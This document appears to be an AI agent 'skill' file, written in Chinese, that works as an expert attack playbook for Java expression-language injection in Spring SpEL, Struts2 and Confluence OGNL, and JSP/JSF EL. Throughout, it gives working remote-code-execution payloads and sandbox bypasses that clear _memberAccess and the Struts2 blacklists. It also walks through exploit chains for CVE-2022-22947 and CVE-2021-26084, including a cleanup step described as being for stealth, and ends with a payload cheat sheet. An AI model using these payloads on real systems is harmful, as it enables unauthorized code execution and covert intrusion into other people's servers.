---
name: expression-language-injection
description: >-
  表达式语言注入手册。当 Java EL、SpEL、OGNL 或 MVEL 表达式可能对攻击者控制的输入求值（位于 Spring、Struts2、Confluence 或类似框架中）时使用。
---

# 技能：表达式语言注入 — 专家攻击手册

> **AI 加载说明**：专家级 EL 注入技术，涵盖 SpEL（Spring）、OGNL（Struts2）和 Java EL（JSP/JSF）。与 SSTI 不同——EL 注入针对的是 Java 框架中的表达式求值器，而非模板引擎。涵盖沙箱绕过、`_memberAccess` 操纵、actuator 滥用以及真实世界的 CVE 利用链。

## 0. 相关路由

- [ssti-server-side-template-injection](../ssti-server-side-template-injection/SKILL.md) 用于模板引擎（Jinja2、FreeMarker、Twig）——不同的攻击面
- [jndi-injection](../jndi-injection/SKILL.md) 当 EL 求值导致 JNDI 查找时

**关键区别**：SSTI 针对模板渲染引擎；EL 注入针对嵌入在 Java 框架中的表达式求值器。它们共享检测探针（`${7*7}`），但在利用阶段有所不同。

---

## 1. 检测 — 多语言探针

```text
${7*7}              → 49 = SpEL, OGNL, or Java EL
#{7*7}              → 49 = SpEL (alternative syntax) or JSF EL
%{7*7}              → 49 = OGNL (Struts2)
${T(java.lang.Math).random()}  → random float = SpEL confirmed
%{#context}         → object dump = OGNL confirmed
```

### 消歧

| 对 `${7*7}` 的响应 | 对 `%{7*7}` 的响应 | 引擎 |
|---|---|---|
| 49 | 字面量 `%{7*7}` | SpEL 或 Java EL |
| 字面量 `${7*7}` | 49 | OGNL（Struts2） |
| 49 | 49 | 两者可能同时生效 |

---

## 2. SpEL（Spring 表达式语言）

### SpEL 出现的位置

- `@Value("${...}")` 注解
- Spring Security 表达式（`@PreAuthorize`）
- Spring Cloud Gateway 路由断言与过滤器
- Thymeleaf `th:text="${...}"`（与 `__${...}__` 预处理结合时）
- 使用 SpEL 的 Spring Data `@Query`

### 通过 Runtime.exec 实现 RCE

```java
${T(java.lang.Runtime).getRuntime().exec("id")}
```

### 带输出捕获的 RCE（Commons IO）

```java
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec("id").getInputStream())}
```

### 带输出捕获的 RCE（Spring StreamUtils）

```java
#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec('whoami').getInputStream()))}
```

### ProcessBuilder（Runtime 被阻止时的替代方案）

```java
${new java.lang.ProcessBuilder(new String[]{"id"}).start()}
```

### Spring Cloud Gateway — CVE-2022-22947

通过 actuator 添加带有 SpEL 过滤器的恶意路由来利用：

```bash
# Step 1: Add route with SpEL in filter (with output capture)
POST /actuator/gateway/routes/hacktest
Content-Type: application/json
{
  "id": "hacktest",
  "filters": [{
    "name": "AddResponseHeader",
    "args": {
      "name": "Result",
      "value": "#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec('whoami').getInputStream()))}"
    }
  }],
  "uri": "http://example.com",
  "predicates": [{"name": "Path", "args": {"_genkey_0": "/hackpath"}}]
}

# Step 2: Refresh routes to apply
POST /actuator/gateway/refresh

# Step 3: Trigger the route
GET /hackpath
# Response header "Result" contains command output

# Step 4: Clean up (important for stealth)
DELETE /actuator/gateway/routes/hacktest
POST /actuator/gateway/refresh
```

### SpEL 沙箱绕过

当使用 `SimpleEvaluationContext`（限制 `T()` 操作符）时：

```java
// Try reflection-based bypass:
${''.class.forName('java.lang.Runtime').getMethod('exec',''.class).invoke(''.class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id')}
```

---

## 3. OGNL（对象图导航语言）

### OGNL 出现的位置

- Apache Struts2 — 主要的 OGNL 使用方
- Confluence Server — 在特定请求路径中使用 OGNL
- 任何使用 `ognl.Ognl.getValue()` 或 `ognl.Ognl.setValue()` 的 Java 应用

### 基础 RCE

```
%{(#cmd='id').(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec(#cmd))}
```

### Struts2 沙箱绕过 — _memberAccess 操纵

Struts2 通过 `SecurityMemberAccess` 限制 OGNL。经典绕过会清除限制：

```
%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```

### Struts2 OgnlUtil 黑名单清除

较新的 Struts2 版本使用类/包黑名单。通过清除 `excludedClasses` 和 `excludedPackageNames` 绕过：

```
%{(#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.excludedClasses.clear()).(#ognlUtil.excludedPackageNames.clear()).(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)).(#cmd='id').(#rt=@java.lang.Runtime@getRuntime().exec(#cmd))}
```

### 关键 Struts2 CVE

| CVE | 向量 | Payload 位置 |
|---|---|---|
| S2-045 (CVE-2017-5638) | Content-Type 头 | Content-Type 中的 `%{...}` |
| S2-046 (CVE-2017-5638) | Multipart 文件名 | 上传文件名中的 OGNL |
| S2-016 (CVE-2013-2251) | `redirect:` / `redirectAction:` 前缀 | URL 参数 |
| S2-048 (CVE-2017-9791) | Struts Showcase | 带 OGNL 的 ActionMessage |
| S2-057 (CVE-2018-11776) | Namespace OGNL | URL 路径 |

### Confluence OGNL — CVE-2021-26084

Confluence Server 允许通过 `queryString` 或 action 参数进行 OGNL 注入：

```bash
POST /pages/createpage-entervariables.action
Content-Type: application/x-www-form-urlencoded

queryString=%5cu0027%2b%7b3*3%7d%2b%5cu0027
# URL-decoded: \u0027+{3*3}+\u0027
# If response contains 9 → confirmed
# Escalate to Runtime.exec for RCE
```

---

## 4. JAVA EL（JSP / JSF）

### Java EL 出现的位置

- JSP 页面：`${expression}` 和 `#{expression}`
- JSF（JavaServer Faces）：值与方法绑定
- 自定义标签库

### RCE Payload

```java
// Java EL with Runtime:
${Runtime.getRuntime().exec("id")}

// Via pageContext (JSP):
${pageContext.request.getServletContext().getClassLoader()}

// Reflection-based:
${"".getClass().forName("java.lang.Runtime").getMethod("exec","".getClass()).invoke("".getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}
```

---

## 5. 检测方法论

```
Input reflected and ${7*7} returns 49?
├── Java application?
│   ├── Struts2? → Try %{...} OGNL payloads
│   │   └── Check Content-Type injection (S2-045)
│   ├── Spring? → Try T(java.lang.Runtime) SpEL
│   │   └── Check /actuator/gateway (Spring Cloud Gateway)
│   ├── Confluence? → Try OGNL via action parameters
│   └── JSP/JSF? → Try Java EL payloads
│
├── Error messages reveal framework?
│   ├── "ognl.OgnlException" → OGNL
│   ├── "SpelEvaluationException" → SpEL
│   └── "javax.el.ELException" → Java EL
│
└── Blocked by sandbox?
    ├── OGNL: clear _memberAccess / excludedClasses
    ├── SpEL: reflection bypass for SimpleEvaluationContext
    └── Try alternative exec methods (ProcessBuilder, ScriptEngine)
```

---

## 6. 快速参考

```text
# SpEL RCE:
${T(java.lang.Runtime).getRuntime().exec("id")}

# OGNL RCE (Struts2):
%{(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec('id'))}

# OGNL with sandbox bypass:
%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec('id'))}

# Java EL RCE:
${"".getClass().forName("java.lang.Runtime").getMethod("exec","".getClass()).invoke("".getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}

# Confluence CVE-2021-26084 probe:
queryString=\u0027%2b{3*3}%2b\u0027

# Spring Cloud Gateway CVE-2022-22947:
POST /actuator/gateway/routes/x  → SpEL in filter args
POST /actuator/gateway/refresh
```
